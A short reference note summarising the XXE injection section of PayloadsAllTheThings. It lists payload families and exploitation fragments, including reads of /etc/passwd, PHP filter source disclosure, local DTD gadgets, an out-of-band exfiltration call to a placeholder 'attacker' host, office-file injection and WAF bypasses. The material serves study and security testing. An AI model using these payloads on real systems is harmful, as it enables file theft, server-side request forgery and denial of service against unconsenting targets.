# Extracted: PayloadsAllTheThings XXE
Source: 05-payloadsallthethings-xxe.md | https://swisskyrepo.github.io/PayloadsAllTheThings/XXE%20Injection/

- Vuln type / sub-variant: payload arsenal - classic, base64 (data: wrapper), PHP wrappers, XInclude, SSRF, DoS (Billion/YAML/Parameter Laughs), error-based (local Linux/Windows DTD, remote DTD), blind OOB (external DTD + PHP filter + Apache Karaf CVE-2018-11788), WAF bypass (charset, JSON), exotic files (SVG/SOAP/DOCX/XLSX/DTD-only).
- Target type: any XML parser; file-upload parsers; JSON endpoints; MITM (DTD-only control).
- Recon signal: `<!ENTITY example "Doe">` expansion test; set Content-Type application/xml.
- Root cause: external entity resolution.
- Exploitation steps: classic `file:///etc/passwd` / `c:/boot.ini`; `php://filter/convert.base64-encode/resource=index.php` for source; Linux local DTD fontconfig fonts.dtd `%constant`; Windows cim20.dtd `%SuperClass`; remote-DTD file/eval/error chain; OOB callhome `http://attacker/?%xxe;`; XLSX inject xl/workbook.xml or sharedStrings.xml, rebuild with `zip -u` (NOT 7z) else magic bytes break; remote DTD + FTP for large/multiline files.
- Bypasses: SYSTEM<->PUBLIC synonym; UTF-16BE via iconv (BOM/first-bytes encoding detection); JSON->XML content-type; HTML/char entities.
- Impact: file read, SSRF, RCE (expect in SVG image href), DoS.
- Bounty: n/a (reference). Cites Detectify Google, Uber, TIBCO CVE-2019-8986, SAML writeups.
- Lesson: keep a tool/wrapper kit - data:/php:/expect:/FTP exfil, oxml_xxe/XXElixir for office docs, xxeserv for FTP+DTD hosting; rebuild office files correctly or the parser rejects them.
